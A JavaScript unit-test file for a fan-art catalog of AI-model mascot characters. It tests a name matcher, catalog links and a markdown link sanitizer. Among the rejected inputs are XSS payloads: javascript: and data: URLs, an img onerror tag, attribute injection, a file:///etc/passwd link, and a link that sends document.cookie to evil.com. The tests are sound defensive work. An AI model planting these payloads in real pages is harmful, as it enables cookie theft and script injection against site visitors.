/**
 * scripts/lib.mjs 的单元测试。只用 Node 内置的 test runner，不需要 npm install。
 *
 *   node --test tests/
 */
import { test, describe } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { existsSync, readFileSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import {
  findUnsafeLinks,
  isWebUrl,
  localAssetPath,
  renderMarkdown,
  safeHref,
  validateCharacter,
} from '../scripts/lib.mjs'

const BASE = 'https://github.com/MJorgin/aigirls-commons/blob/main/characters/demo-girl/'

describe('AIgirls 角色匹配器', () => {
  const script = fileURLToPath(new URL('../skills/aigirls/scripts/match.mjs', import.meta.url))
  const catalog = fileURLToPath(new URL('../site/data/characters.json', import.meta.url))
  const lookup = (query, ...args) => JSON.parse(execFileSync(process.execPath, [script, query, '--catalog', catalog, ...args]))

  test('常见版本名只匹配对应的模型家族', () => {
    for (const [query, id] of [
      ['DeepSeek R1', 'deepseek-whale-girl'],
      ['deepseek-r1-0528', 'deepseek-whale-girl'],
      ['Kimi K2.5', 'kimi-girl'],
      ['GPT-4o-mini', 'gpt-dragon-girl'],
      ['Claude Sonnet4.5', 'claude-girl'],
      ['Qwen3.5', 'qwen-daxiaojie'],
      ['MetaLlama3.1', 'llama-girl'],
      ['MiniMax-M3', 'minimax-girl'],
      ['MiniMax M2.5', 'minimax-girl'],
    ]) {
      const { matches } = lookup(query)
      assert.deepEqual(matches.map(m => [m.id, m.match]), [[id, 'model-family']], query)
    }
  })

  test('连写工具名保留多种形象和相关模型，角色名排在别名前', () => {
    const { matches, relatedModel } = lookup('ClaudeCode', '--category', 'agent-harness')
    assert.equal(matches[0].id, 'claude-code-claudia')
    assert.equal(matches[0].match, 'name')
    assert.ok(matches.some(m => m.id === 'claude-clawd' && m.match === 'alias'))
    assert.ok(matches.some(m => m.id === 'dsh-agent-conductor' && m.match === 'alias'))
    assert.equal(relatedModel.id, 'claude-girl')
    assert.equal(lookup('ＱｗｅｎＣｏｄｅ').relatedModel.id, 'qwen-daxiaojie')
    assert.equal(lookup('ClaudeCode娘').relatedModel.id, 'claude-girl')
    assert.equal(lookup('Codex CLI').relatedModel.id, 'gpt-dragon-girl')
    assert.equal(lookup('Open Code').matches[0].id, 'opencode-girl')
  })

  test('不跨类别匹配，也不把相似前缀、其他家族的版本名当作命中', () => {
    assert.deepEqual(lookup('ClaudeCode', '--category', 'model'), { query: 'ClaudeCode', matches: [], relatedModel: null })
    for (const query of ['ClaudeCode2', 'GPT-4office', 'Gemini Opus 3', 'Qwen R1', 'DeepSeek R1x']) {
      assert.deepEqual(lookup(query).matches, [], query)
    }
  })

  test('DSH 可列出两张图集，工具名能查到对应单图、行列和出处', () => {
    const [fleet] = lookup('DSH').matches
    assert.equal(fleet.id, 'dsh-agent-conductor')
    const crew = fleet.works.find(w => w.id === 'dsh-crew-atlas')
    const models = fleet.works.find(w => w.id === 'dsh-model-atlas')
    assert.equal(crew.tiles.length, 12)
    assert.equal(models.tiles.length, 9)
    for (const [query, id, row, column, atlas] of [
      ['Cursor CLI', 'cursor', 1, 4, crew],
      ['DSH Cursor', 'cursor', 1, 4, crew],
      ['OpenCode', 'opencode', 2, 2, crew],
      ['Claude Code', 'claude-code', 1, 2, crew],
      ['Oh My Pi', 'omp', 3, 4, crew],
      ['Ark Code', 'ark', 3, 3, models],
    ]) {
      const match = lookup(query).matches.find(c => c.id === fleet.id)
      assert.equal(match.match, 'alias', query)
      const avatar = match.matchedAvatar
      assert.deepEqual([avatar.id, avatar.row, avatar.column], [id, row, column], query)
      assert.match(avatar.image, /^https:\/\/raw\.githubusercontent\.com\//)
      assert.equal(avatar.image, atlas.tiles.find(t => t.id === id).image)
      assert.equal(avatar.atlas.source, atlas.source)
      assert.equal(avatar.atlas.license, atlas.license)
      assert.ok(avatar.atlas.permissionUrl.endsWith(atlas === crew ? '#经典头像' : '#模型头像'))
    }
  })

  test('同名工具的独立档案优先，裸模型名只返回模型，指定 DSH 直达复用头像', () => {
    const codex = lookup('Codex CLI').matches
    assert.deepEqual(codex.map(c => c.id), ['codex-girl', 'dsh-agent-conductor'])
    for (const query of ['GPT', 'DeepSeek', 'MiniMax', 'Qwen']) {
      assert.deepEqual(lookup(query).matches.map(c => c.category), ['model'], query)
    }
    const [gpt] = lookup('GPT').matches
    const scoped = lookup('DSH GPT').matches
    assert.deepEqual(scoped.map(c => c.id), ['dsh-agent-conductor'])
    assert.equal(scoped[0].matchedAvatar.id, 'codex')
    assert.equal(gpt.relatedAvatars.find(a => a.id === 'codex').image, scoped[0].matchedAvatar.image)
    assert.deepEqual(lookup('DSH Cursor', '--category', 'model').matches, [])
    assert.deepEqual(lookup('GPT', '--category', 'agent-harness').matches, [])
    assert.equal(lookup('ark-code-latest').matches[0].matchedAvatar.id, 'ark')
    assert.equal(lookup('omp').matches[0].matchedAvatar.id, 'omp')
    assert.equal(lookup('DSH MiniMax').matches[0].matchedAvatar.id, 'minimax')
    assert.equal(lookup('大肥鱼指挥官').matches[0].id, 'dsh-agent-conductor')
  })

  test('别名定位到的图鉴肖像和提示词可追溯到对应档案', () => {
    const [seed] = lookup('豆包').matches
    assert.equal(seed.id, 'seed-girl')
    assert.ok(seed.portrait.image.endsWith('/portraits/doubao.webp'))
    assert.ok(seed.portrait.credits.includes('docs/readme-art.md'))
    const [codex] = lookup('Codex CLI').matches
    assert.equal(codex.id, 'codex-girl')
    assert.ok(codex.works.some(w => w.image?.endsWith('/codex-girl/gallery/proofreader.webp')))
    assert.ok(codex.prompts.some(p => p.source.endsWith('/codex-girl/prompts/proofreader.md')))
  })
})

describe('图鉴目录', () => {
  const root = new URL('../', import.meta.url)
  const { characters } = JSON.parse(readFileSync(new URL('site/data/characters.json', root), 'utf8'))
  const homepages = ['README.md', 'README.en.md'].map(name => {
    const page = readFileSync(new URL(name, root), 'utf8')
    const imageLinks = new Map([...page.matchAll(/<a href="([^"]+)">\s*<img src="([^"]+)"/g)]
      .map(([, href, src]) => [src, href]))
    return { name, page, imageLinks }
  })

  test('DSH 每格都有独立预览，关联档案指向同一张图片', () => {
    const fleet = characters.find(c => c.id === 'dsh-agent-conductor')
    const images = new Set()
    for (const tile of fleet.works.flatMap(work => work.tiles ?? [])) {
      const path = `characters/${fleet.id}/gallery/avatars/${tile.id}.webp`
      assert.ok(tile.src.endsWith('/' + path), tile.id)
      assert.ok(existsSync(new URL(path, root)), path)
      assert.ok(fleet.readmeHtml.includes(path), tile.id)
      for (const id of tile.profiles ?? []) {
        assert.ok(characters.find(c => c.id === id)?.readmeHtml.includes(path), id)
      }
      images.add(tile.src)
    }
    assert.equal(images.size, 21)
  })

  test('两版首页的 DSH 全身 Q 版与独立作品、原图对照一致', () => {
    const comparison = readFileSync(new URL('docs/dsh-chibi.md', root), 'utf8')
    const fleet = characters.find(c => c.id === 'dsh-agent-conductor')
    const works = characters.flatMap(c => c.works)
    const paths = new Set()
    for (const id of ['dsh-captain-chibi', 'minimax-chibi', 'dsh-ark-chibi', 'dsh-oh-my-pi-chibi']) {
      const work = works.find(w => w.id === id)
      assert.ok(work, id)
      const path = work.src.split('/main/')[1]
      const source = work.source.split('/main/')[1]
      assert.match(path, /\/gallery\/chibi\/.+\.webp$/)
      assert.ok(existsSync(new URL(path, root)), path)
      assert.ok(fleet.readmeHtml.includes(path), id)
      assert.ok(comparison.includes('../' + path), id)
      for (const { imageLinks } of homepages) {
        assert.equal(imageLinks.get('./' + path), './' + source, id)
      }
      paths.add(path)
    }
    assert.equal(paths.size, 4)
  })

  test('中英文首页均能进入所有档案与提示词，肖像文件和档案一致', () => {
    for (const { name, page, imageLinks } of homepages) {
      for (const { id, prompts, portrait } of characters) {
        const profile = `./characters/${id}/README.md`
        assert.ok(page.includes(profile), `${name} 缺少 ${profile}`)
        for (const { id: file } of prompts) {
          const link = `./characters/${id}/prompts/${file}.md`
          assert.ok(page.includes(link), `${name} 缺少 ${link}`)
        }
        if (!portrait) continue
        const path = './docs/images/portraits/' + new URL(portrait.image).pathname.split('/').at(-1)
        assert.ok(existsSync(new URL(path, root)), path)
        assert.equal(imageLinks.get(path)?.split('#')[0], profile, `${name} 肖像与 ${id} 档案不对应`)
      }
    }
  })

  test('提示词里的相对链接从 prompts 子目录解析', () => {
    const whale = characters.find(c => c.id === 'deepseek-whale-girl')
    const { html } = whale.prompts.find(p => p.id === 'turnaround')
    assert.ok(html.includes('/main/characters/deepseek-whale-girl/sheet/turnaround.webp'))
    assert.ok(html.includes('/main/docs/images/portraits/deepseek.webp'))
  })
})

/* ------------------------------------------------------------- safeHref */

describe('safeHref', () => {
  test('放行 http、https 和 mailto', () => {
    assert.equal(safeHref('https://example.com/a?b=1', BASE), 'https://example.com/a?b=1')
    assert.equal(safeHref('http://example.com', BASE), 'http://example.com')
    assert.equal(safeHref('mailto:a@b.com', BASE), 'mailto:a@b.com')
  })

  test('拒绝可执行协议', () => {
    for (const href of [
      'javascript:alert(1)',
      'JavaScript:alert(1)',
      'JAVASCRIPT:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'vbscript:msgbox(1)',
      'file:///etc/passwd',
      'blob:https://example.com/abc',
    ]) {
      assert.equal(safeHref(href, BASE), null, href)
    }
  })

  test('没有 base 时保留锚点和站内路径', () => {
    assert.equal(safeHref('#top'), '#top')
    assert.equal(safeHref('/root'), '/root')
  })

  test('锚点和站内绝对路径有 base 时也保持原样', () => {
    assert.equal(safeHref('#top', BASE), '#top')
    assert.equal(safeHref('/root', BASE), '/root')
    assert.equal(safeHref('//example.com/x', BASE), '//example.com/x')
  })

  test('相对路径按 base 解析成绝对地址', () => {
    assert.equal(safeHref('../../LICENSE-ASSETS.md', BASE), 'https://github.com/MJorgin/aigirls-commons/blob/main/LICENSE-ASSETS.md')
    assert.equal(safeHref('./sheet/a.webp', BASE), `${BASE}sheet/a.webp`)
  })

  test('无法解析的带协议地址直接拒绝', () => {
    assert.equal(safeHref('http://', BASE), null)
  })
})

/* -------------------------------------------------------- renderMarkdown */

describe('renderMarkdown 链接安全', () => {
  test('图鉴肖像只生成可追溯的文字链接，外部图片不自动加载', () => {
    const html = renderMarkdown('![鲸鱼娘](../../docs/images/portraits/deepseek.webp)', { linkBase: BASE })
    assert.equal(html, '<p><a href="https://github.com/MJorgin/aigirls-commons/blob/main/docs/images/portraits/deepseek.webp" rel="noreferrer">鲸鱼娘</a></p>')
  })

  test('不安全协议的链接退化成纯文本，不产生 href', () => {
    const html = renderMarkdown("[点我](javascript:location='//evil.com/?c='+document.cookie)")
    assert.ok(!html.includes('href'), html)
    assert.ok(!html.includes('javascript:'), html)
    assert.ok(html.includes('点我'), html)
  })

  test('data: 和大写协议同样被拦', () => {
    for (const md of ['[d](data:text/html,hi)', '[v](VBScript:msgbox)', '[j](JaVaScRiPt:alert)']) {
      const html = renderMarkdown(md)
      assert.ok(!html.includes('href'), md)
    }
  })

  test('正常链接保留，并且 & 被转义', () => {
    const html = renderMarkdown('[链接](https://example.com/a?b=1&c=2)')
    assert.equal(html, '<p><a href="https://example.com/a?b=1&amp;c=2" rel="noreferrer">链接</a></p>')
  })

  test('相对链接按 linkBase 解析', () => {
    const html = renderMarkdown('[许可](../../LICENSE-ASSETS.md)', { linkBase: BASE })
    assert.ok(html.includes('href="https://github.com/MJorgin/aigirls-commons/blob/main/LICENSE-ASSETS.md"'), html)
  })

  test('裸 HTML 被转义', () => {
    const html = renderMarkdown('<img src=x onerror=alert(1)>')
    assert.equal(html, '<p>&lt;img src=x onerror=alert(1)&gt;</p>')
  })

  test('属性里的引号不会逃出 href', () => {
    const html = renderMarkdown('[x](https://example.com/"onmouseover="alert(1))')
    assert.ok(!html.includes('onmouseover="alert'), html)
  })
})

describe('renderMarkdown 行内代码', () => {
  test('行内代码里的链接和加粗不再被解析', () => {
    const html = renderMarkdown('看 `[a](b)` 和 `**x**`')
    assert.equal(html, '<p>看 <code>[a](b)</code> 和 <code>**x**</code></p>')
  })

  test('行内代码里的 HTML 仍然转义', () => {
    assert.equal(renderMarkdown('`<b>`'), '<p><code>&lt;b&gt;</code></p>')
  })

  test('不成对的反引号保持原样', () => {
    assert.equal(renderMarkdown('`abc'), '<p>`abc</p>')
    assert.equal(renderMarkdown('``'), '<p>``</p>')
  })

  test('代码外的链接和加粗照常工作', () => {
    assert.equal(renderMarkdown('**粗** [链](https://a.com)'), '<p><strong>粗</strong> <a href="https://a.com" rel="noreferrer">链</a></p>')
  })
})

describe('renderMarkdown 结构', () => {
  test('标题整体下移一级，站点顶部已有大标题', () => {
    assert.equal(renderMarkdown('# 一级'), '<h2>一级</h2>')
    assert.equal(renderMarkdown('## 二级'), '<h3>二级</h3>')
  })

  test('表格', () => {
    const html = renderMarkdown('| a | b |\n| --- | --- |\n| 1 | 2 |')
    assert.equal(
      html,
      '<div class="table-wrap"><table><thead><tr><th>a</th><th>b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table></div>'
    )
  })

  test('任务列表', () => {
    const html = renderMarkdown('- [x] 完成\n- [ ] 待办')
    assert.ok(html.includes('<li class="task"><span class="box">☑</span>完成</li>'), html)
    assert.ok(html.includes('<li class="task"><span class="box">☐</span>待办</li>'), html)
  })

  test('围栏代码块里的 HTML 被转义', () => {
    const html = renderMarkdown('```\n<script>alert(1)</script>\n```')
    assert.equal(html, '<pre><code>&lt;script&gt;alert(1)&lt;/script&gt;</code></pre>')
  })

  test('围栏代码块里的链接不会被渲染', () => {
    const html = renderMarkdown('```\n[x](javascript:alert(1))\n```')
    assert.ok(!html.includes('<a '), html)
  })
})

/* ------------------------------------------------------- findUnsafeLinks */

describe('findUnsafeLinks', () => {
  test('找出不安全协议，忽略行内代码和围栏代码块', () => {
    const md = [
      '正文 [a](javascript:alert) 和 [b](https://ok.com)',
      '行内 `[c](javascript:ok)`',
      '```',
      '[d](javascript:ok)',
      '```',
    ].join('\n')
    assert.deepEqual(findUnsafeLinks(md), ['javascript:alert'])
  })

  test('没有不安全链接时返回空数组', () => {
    assert.deepEqual(findUnsafeLinks('[a](https://x.com) [b](#top) [c](../d.md)'), [])
  })

  test('去重', () => {
    assert.deepEqual(findUnsafeLinks('[a](javascript:x) [b](javascript:x)'), ['javascript:x'])
  })
})

/* ------------------------------------------------------------ 路径工具 */

describe('isWebUrl', () => {
  test('接受 http(s)', () => {
    assert.ok(isWebUrl('https://example.com'))
    assert.ok(isWebUrl('http://example.com/a?b=1'))
  })

  test('拒绝其他协议、空格和非字符串', () => {
    for (const v of ['javascript:alert(1)', 'ftp://example.com', 'https://example.com/a b', '', null, undefined, 42]) {
      assert.equal(isWebUrl(v), false, String(v))
    }
  })
})

describe('localAssetPath', () => {
  test('接受目录内的相对路径', () => {
    assert.equal(localAssetPath('./a.webp'), 'a.webp')
    assert.equal(localAssetPath('a/b.webp'), 'a/b.webp')
  })

  test('拒绝越界和带协议分隔符的路径', () => {
    for (const v of ['../a.webp', 'a/../../b.webp', '/abs.webp', 'a//b.webp', 'https://x.com/a.webp', 'a%2Fb.webp', 42, null]) {
      assert.equal(localAssetPath(v), null, String(v))
    }
  })
})

/* ------------------------------------------------------ validateCharacter */

const VALID_META = {
  id: 'demo-girl',
  name: { zh: '示例娘', en: 'Demo-chan' },
  aliases: ['别名'],
  owner: { name: 'Example', company: 'Example Inc.', url: 'https://example.com', brandColor: '#112233' },
  category: 'model',
  origin: 'community',
  status: 'stub',
  since: '2026',
  updated: '2026-01-01',
  license: 'CC-BY-4.0',
  palette: ['#112233', '#445566'],
  glyph: '例',
  tags: ['标签'],
  summary: { zh: '一句话说清这是谁的形象、谁在做二创、是不是官方。' },
  links: [{ label: '官方站点', url: 'https://example.com' }],
  maintainers: [],
}

function makeEntry(meta = {}, rest = {}) {
  return {
    id: 'demo-girl',
    dir: '/nonexistent/demo-girl',
    readme: '设定卡正文。',
    prompts: [],
    works: [],
    sheets: [],
    ...rest,
    meta: { ...VALID_META, ...meta },
  }
}

const errorsOf = (entry) => validateCharacter(entry).errors

describe('validateCharacter 基准', () => {
  test('完整条目没有错误', () => {
    assert.deepEqual(errorsOf(makeEntry()), [])
  })

  test('缺 character.json 时报错并提前返回', () => {
    const res = validateCharacter({ id: 'demo-girl', meta: null, works: [], sheets: [], prompts: [], readme: '' })
    assert.equal(res.errors.length, 1)
    assert.match(res.errors[0], /缺少 character\.json/)
  })

  test('id 与目录名不一致', () => {
    assert.ok(errorsOf(makeEntry({}, { id: 'other-girl' })).some((e) => /与目录名/.test(e)))
  })
})

describe('validateCharacter 与 schema 对齐', () => {
  test('未定义的顶层字段报错（拼错字段名不再静默通过）', () => {
    const errors = errorsOf(makeEntry({ categor: 'model' }))
    assert.ok(errors.some((e) => /未定义的字段：categor/.test(e)), errors)
  })

  test('未定义的嵌套字段报错', () => {
    assert.ok(errorsOf(makeEntry({ name: { zh: '示例娘', jp: 'デモ' } })).some((e) => /name 有未定义的字段：jp/.test(e)))
    assert.ok(errorsOf(makeEntry({ owner: { name: 'Example', site: 'x' } })).some((e) => /owner 有未定义的字段：site/.test(e)))
    assert.ok(errorsOf(makeEntry({ summary: { zh: '一句话说清这是谁的形象、谁在做二创。', x: 1 } })).some((e) => /summary 有未定义的字段：x/.test(e)))
  })

  test('id 命名规则', () => {
    assert.ok(errorsOf(makeEntry({ id: 'Demo_Girl' })).some((e) => /id 只能是/.test(e)))
    assert.ok(errorsOf(makeEntry({ id: '-demo' })).some((e) => /id 只能是/.test(e)))
    assert.deepEqual(errorsOf(makeEntry({ id: 'demo-girl-2' }, { id: 'demo-girl-2' })), [])
  })

  test('_template 目录豁免 id 规则', () => {
    assert.deepEqual(errorsOf(makeEntry({ id: '_template' }, { id: '_template' })), [])
  })

  test('palette 最多 4 项', () => {
    assert.ok(errorsOf(makeEntry({ palette: ['#111111', '#222222', '#333333', '#444444', '#555555'] })).some((e) => /palette 最多 4 项/.test(e)))
  })

  test('tags 最多 8 项', () => {
    const tags = Array.from({ length: 9 }, (_, i) => `t${i}`)
    assert.ok(errorsOf(makeEntry({ tags })).some((e) => /tags 最多 8 项/.test(e)))
  })

  test('summary.zh 至少 8 个字', () => {
    assert.ok(errorsOf(makeEntry({ summary: { zh: '太短了' } })).some((e) => /summary\.zh 至少 8 个字/.test(e)))
  })

  test('tags 必须是字符串数组', () => {
    assert.ok(errorsOf(makeEntry({ tags: '标签' })).some((e) => /tags 必须是字符串数组/.test(e)))
    assert.ok(errorsOf(makeEntry({ tags: [1, 2] })).some((e) => /tags 必须是字符串数组/.test(e)))
  })

  test('owner.url 和 owner.brandColor 格式', () => {
    assert.ok(errorsOf(makeEntry({ owner: { name: 'E', url: 'javascript:alert(1)' } })).some((e) => /owner\.url/.test(e)))
    assert.ok(errorsOf(makeEntry({ owner: { name: 'E', brandColor: 'red' } })).some((e) => /owner\.brandColor/.test(e)))
  })
})

describe('validateCharacter links', () => {
  test('links[].url 必须是 http(s)', () => {
    const errors = errorsOf(makeEntry({ links: [{ label: '恶意', url: 'javascript:alert(1)' }] }))
    assert.ok(errors.some((e) => /links\[0\]\.url 必须是 http\(s\)/.test(e)), errors)
  })

  test('links[] 缺 label 报错', () => {
    assert.ok(errorsOf(makeEntry({ links: [{ url: 'https://example.com' }] })).some((e) => /links\[0\] 缺少 label/.test(e)))
  })

  test('links[] 有未定义字段报错', () => {
    assert.ok(errorsOf(makeEntry({ links: [{ label: 'a', url: 'https://a.com', title: 'x' }] })).some((e) => /未定义的字段：title/.test(e)))
  })

  test('links 不是数组时报错', () => {
    assert.ok(errorsOf(makeEntry({ links: { label: 'a', url: 'https://a.com' } })).some((e) => /links 必须是数组/.test(e)))
  })

  test('正常的 links 通过', () => {
    assert.deepEqual(errorsOf(makeEntry({ links: [{ label: 'a', url: 'https://a.com' }, { label: 'b', url: 'http://b.com' }] })), [])
  })
})

describe('validateCharacter 正文链接安全', () => {
  test('README 里的不安全协议链接报错', () => {
    const errors = errorsOf(makeEntry({}, { readme: '正文 [点我](javascript:alert(1))' }))
    assert.ok(errors.some((e) => /README\.md 里有不允许的链接协议/.test(e)), errors)
  })

  test('提示词里的不安全协议链接报错，并指明文件', () => {
    const errors = errorsOf(
      makeEntry({}, { prompts: [{ id: 'base', title: 'base', body: '[x](data:text/html,hi)' }] })
    )
    assert.ok(errors.some((e) => /prompts\/base\.md 里有不允许的链接协议/.test(e)), errors)
  })

  test('代码块里的同类写法不误报', () => {
    const errors = errorsOf(makeEntry({}, { readme: '```\n[x](javascript:alert(1))\n```' }))
    assert.deepEqual(errors, [])
  })
})

describe('validateCharacter 资产', () => {
  const asset = (over) => ({ id: 'a1', title: '图', attribution: 'named', author: '作者', source: 'https://example.com/post', ...over })

  test('声明署名但没有 author 报错', () => {
    assert.ok(errorsOf(makeEntry({}, { sheets: [asset({ author: '' })] })).some((e) => /声明了署名/.test(e)))
  })

  test('选择匿名却留着 author 报错', () => {
    assert.ok(errorsOf(makeEntry({}, { sheets: [asset({ attribution: 'anonymous' })] })).some((e) => /选择了匿名/.test(e)))
  })

  test('缺原帖和 Issue 链接报错', () => {
    assert.ok(errorsOf(makeEntry({}, { sheets: [asset({ source: undefined })] })).some((e) => /缺少原帖或投稿 Issue/.test(e)))
  })

  test('展示图片必须登记许可或授权', () => {
    const errors = errorsOf(makeEntry({}, { sheets: [asset({ src: './a.webp' })] }))
    assert.ok(errors.some((e) => /展示图片需登记作品许可/.test(e)), errors)
  })

  test('图集校验单格来源路径、坐标、别名和整组展示授权', () => {
    const tile = { id: 'cat', name: '猫', description: '白猫', row: 1, column: 1, src: 'https://example.com/cat.webp' }
    const check = (tiles, license = 'CC-BY-4.0') => errorsOf(makeEntry({}, { works: [asset({ tiles, license })] })).join('\n')
    assert.equal(check([tile]), '')
    assert.match(check([tile], null), /展示图片需登记/)
    assert.match(check([tile, tile]), /图格位置重复/)
    assert.match(check([tile, { ...tile, column: 2 }]), /图格 id 重复/)
    assert.match(check([{ ...tile, src: '../cat.webp' }]), /src 必须指向/)
    assert.match(check([{ ...tile, column: 0 }]), /行列从 1 开始/)
    assert.match(check([{ ...tile, aliases: [false] }]), /aliases 必须是字符串数组/)
  })

  test('资产 id 跨作品和设定图不能重复', () => {
    const errors = errorsOf(makeEntry({}, { sheets: [asset()], works: [asset()] }))
    assert.ok(errors.some((e) => /资产 id 重复：a1/.test(e)), errors)
  })

  test('来源链接必须是 http(s)', () => {
    const errors = errorsOf(makeEntry({}, { sheets: [asset({ source: 'javascript:alert(1)', issueUrl: undefined })] }))
    assert.ok(errors.some((e) => /缺少原帖|必须是 http\(s\)/.test(e)), errors)
  })
})
